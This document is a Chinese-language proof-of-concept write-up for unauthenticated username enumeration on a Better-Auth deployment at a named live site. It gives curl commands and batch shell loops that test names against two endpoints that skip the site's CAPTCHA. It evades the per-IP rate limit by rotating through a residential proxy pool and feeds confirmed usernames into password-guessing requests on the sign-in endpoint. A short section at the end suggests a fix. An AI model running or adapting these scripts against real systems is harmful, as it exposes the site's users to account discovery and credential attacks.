# Better-Auth 未认证用户名存在性枚举（双端点）
# 实测目标：https://cardcrypted.com（同代码实例 https://sandbox.cardcrypted.com 同样成立）
# 前置：零账号 / 零 Cookie / 零 Turnstile token

T=https://<target>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ============================================================
# 0) 背景：同站「动作型」账号入口全部强制 Turnstile
# ============================================================
# POST /api/auth/sign-up/email            -> 400 {"message":"CAPTCHA verification required."}
# POST /api/auth/sign-in/email            -> 400 {"message":"CAPTCHA verification required."}
# POST /api/auth/sign-in/username         -> 400 {"message":"CAPTCHA verification required."}
# POST /api/auth/request-password-reset   -> 400 {"message":"CAPTCHA verification required."}
# 对照组（需要会话的端点）：
#   GET  get-session         -> 200 null
#   GET  list-sessions       -> 401 UNAUTHORIZED
#   POST change-email/delete-user/two-factor/enable -> 401 UNAUTHORIZED
#   POST reset-password      -> 400 INVALID_TOKEN
#   forget-password / set-password / verify-email / admin/* / api-key/* / organization/* -> 404（未挂载）
# => 人机校验只覆盖「要做动作」的入口，没覆盖「只查重」的入口：
#    枚举面实际绕过了站点的人机校验边界（32 条端点矩阵逐条实测）。

# ============================================================
# 1) 端点 A（首选）：POST /api/auth/is-username-available
#    不需要 Origin、不需要会话、不需要验证码；响应恒 200，只看布尔值
# ============================================================

# ---- 阳性：已注册 ----
curl -sk --noproxy '*' -A "$UA" \
  -H 'Content-Type: application/json' -H "Origin: $T" \
  -X POST "$T/api/auth/is-username-available" \
  --data-binary '{"username":"<已知存在的用户名>"}'
# -> HTTP 200
#    {"available":false}

# ---- 阴性：未注册 ----
curl -sk --noproxy '*' -A "$UA" \
  -H 'Content-Type: application/json' -H "Origin: $T" \
  -X POST "$T/api/auth/is-username-available" \
  --data-binary '{"username":"zzz9k2x7q1"}'
# -> HTTP 200
#    {"available":true}

# ---- 注意：本端点**不带 Origin 同样可用**（与 update-user 不同）----
curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
  -X POST "$T/api/auth/is-username-available" --data-binary '{"username":"<候选名>"}'
# -> HTTP 200（限流窗口内正常返回布尔值）

# 判据：同一 URL、同一头部，只改 username，200 体内 available 布尔值稳定二分。

# ============================================================
# 2) 端点 B（备用 / 交叉印证）：POST /api/auth/update-user
#    先查重后鉴权：已注册 400，未注册 401；必须带 Origin
# ============================================================

# ---- 0) 前置校准：不带 Origin 会被 CSRF 保护挡掉 ----
curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
  -X POST "$T/api/auth/update-user" --data-binary '{"username":"probe0"}'
# -> 403 {"message":"Missing or null Origin","code":"MISSING_OR_NULL_ORIGIN"}
#    补上 -H "Origin: $T" 即进入业务层；若一直 403 就是头没带对（不是漏洞不存在）

# ---- 1) 阳性：已注册用户名 ----
curl -sk --noproxy '*' -A "$UA" \
  -H 'Content-Type: application/json' -H "Origin: $T" \
  -X POST "$T/api/auth/update-user" --data-binary '{"username":"<已知存在的用户名>"}'
# -> HTTP 400
#    {"message":"Username is already taken. Please try another.","code":"USERNAME_IS_ALREADY_TAKEN"}

# ---- 2) 阴性：不存在的用户名 ----
curl -sk --noproxy '*' -A "$UA" \
  -H 'Content-Type: application/json' -H "Origin: $T" \
  -X POST "$T/api/auth/update-user" --data-binary '{"username":"nope1_<随机串>"}'
# -> HTTP 401
#    {"message":"Unauthorized","code":"UNAUTHORIZED"}

# ---- 3) 对照组（排除「统一拦截层伪造二分」）----
curl ... --data-binary '{"name":"NoSession"}'              # 无 username 字段 -> 401 UNAUTHORIZED
curl ... --data-binary '{"role":"admin"}'                  # 只有特权字段   -> 401 UNAUTHORIZED
curl ... --data-binary '{"username":"root","role":"admin"}'
# -> 400 USERNAME_IS_ALREADY_TAKEN（若 root 已占用）
#    => username 唯一性查询发生在「会话校验」与「字段白名单(FIELD_NOT_ALLOWED)」之前

# ============================================================
# 3) 批量枚举（两版脚本，按目标限流选）
# ============================================================

# ---- 3a) is-username-available 布尔版（首选）----
while read -r n; do
  body=$(curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
    -H "Origin: $T" -X POST "$T/api/auth/is-username-available" \
    --data-binary "{\"username\":\"$n\"}" -w '\n%{http_code}')
  code=$(printf '%s' "$body" | tail -n1)
  case "$code:$body" in
    200:*'"available":false'*) echo "EXISTS  $n" ;;
    200:*'"available":true'*)  echo "ABSENT  $n" ;;
    429:*) echo "RATE-LIMIT $n（换出口后重试）" ;;
    *)     echo "UNKNOWN $n $body" ;;
  esac
  sleep 0.4
done < names.txt

# ---- 3b) update-user 状态码版（旧路径，8 连发未触限）----
while read -r n; do
  code=$(curl -sk --noproxy '*' -A "$UA" \
    -H 'Content-Type: application/json' -H "Origin: $T" \
    -X POST "$T/api/auth/update-user" --data-binary "{\"username\":\"$n\"}" \
    -o /tmp/o.$$ -w '%{http_code}')
  case "$code" in
    400) echo "EXISTS  $n" ;;
    401) echo "ABSENT  $n" ;;
    *)   echo "UNKNOWN $n http=$code body=$(cat /tmp/o.$$)" ;;
  esac
  sleep 0.4
done < names.txt

# ============================================================
# 4) 限流实测（只对 is-username-available 成立，按出口 IP 分桶）
# ============================================================
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
for i in $(seq 1 30); do
  curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' -H "Origin: $T" \
    -X POST "$T/api/auth/is-username-available" \
    --data-binary "{\"username\":\"rlprobe$i\"}" -o /dev/null -w '%{http_code} '
done
# 输出：第 1~19 次 200，第 20~30 次 429
# 429 响应头含 x-retry-after: 40
# 429 体：{"message":"Too many requests. Please try again later."}

# 切住宅出口（平台代理池）后同一端点立即恢复 200 且二分正确：
curl -sk -x http://127.0.0.1:17890 -A "$UA" \
  -H 'Content-Type: application/json' -H "Origin: $T" \
  -X POST "$T/api/auth/is-username-available" --data-binary '{"username":"<已知存在的用户名>"}'
# -> {"available":false}
# => 桶按出口 IP 绑定，换 IP 即换桶。

# ============================================================
# 5) 枚举结果直接衔接口令面
# ============================================================
curl -sk --noproxy '*' -A "$UA" \
  -H 'Content-Type: application/json' -H "Origin: $T" \
  -X POST "$T/api/auth/sign-in/username" \
  --data-binary '{"username":"<已确认存在的用户名>","password":"<候选口令>"}'
# 本目标上 sign-in/username 前置 Turnstile：无 x-captcha-token 时恒 400 CAPTCHA verification required
# （只认 header x-captcha-token + CF widget 铸出的 token；需 Playwright 铸造后才能转口令验证）

# ============================================================
# 判据 / 证伪 / 失败常见原因 / 影响边界
# ============================================================
# 成立三件套：
#   a. 同一 URL、同一头部，只改 username，稳定二分：
#      A: 200 available=false vs true ；B: 400 USERNAME_IS_ALREADY_TAKEN vs 401 UNAUTHORIZED
#   b. 对照组 {"name":...}/{"role":...} 恒 401 —— 证明不是统一拦截层
#   c. 同站 sign-up/sign-in/request-password-reset 回 CAPTCHA required，而枚举端点不回
#      —— 证明人机校验边界被旁路
#
# 证伪条件：若已注册与未注册用户名返回同一 available 值 / 同一状态码，或该端点实际要求会话、
#   Origin 或验证码，则本结论不成立。
#
# 失败常见原因：
#   · update-user 一律 403 MISSING_OR_NULL_ORIGIN -> 没带 Origin 头（最容易踩）
#   · 一律 401、连已知存在的账号也 401 -> 该实例已修复（先鉴权再查重）或被前置层接管
#   · 一律 429 -> 出口 IP 配额耗尽；查 x-retry-after，换出口或降速
#   · 用户名大小写：查询按 lower 归一，批量前先去重小写
#
# 影响边界（不夸大）：
#   仅「未认证用户名存在性枚举」+「人机校验旁路」，未由此取得任何会话、后台权限或发卡通道。
#   它是定向口令验证的前置使能条件，不是权限获取。
#   正确修复：未认证分支统一返回 401；把 is-username-available 纳入同一 Turnstile 闸门；
#   不对未认证调用返回真实唯一性结果。